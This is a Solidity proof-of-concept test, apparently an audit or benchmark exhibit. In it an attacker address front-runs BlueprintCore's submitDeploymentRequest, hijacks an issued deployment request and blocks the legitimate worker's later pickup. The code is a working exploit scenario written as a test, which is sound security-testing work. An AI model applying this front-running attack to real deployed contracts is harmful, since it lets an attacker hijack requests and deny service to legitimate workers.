// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L06_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBAD);
    address internal constant LEGIT_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _newIssuedRequest(bytes32 pid) internal returns (bytes32 req) {
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Request 1: legitimate worker picks it up successfully before any attack.
        bytes32 pid1 = keccak256("project-one");
        bytes32 req1 = _newIssuedRequest(pid1);
        bytes memory data1 = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, pid1, req1
        );
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), data1);
        assertTrue(okBefore, "legitimate pickup should succeed before attack");

        // Request 2: attacker front-runs and hijacks the issued request.
        bytes32 pid2 = keccak256("project-two");
        bytes32 req2 = _newIssuedRequest(pid2);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (BlueprintCore.Status st, address picked) = blueprint.requestDeploymentStatus(req2);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "attacker did not pick up request");
        assertEq(picked, ATTACKER, "attacker not recorded as worker");

        // Fresh legitimate pickup on the hijacked request must now revert.
        bytes memory data2 = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, pid2, req2
        );
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), data2);
        assertFalse(okAfter, "legitimate worker should be blocked after hijack");
    }
}
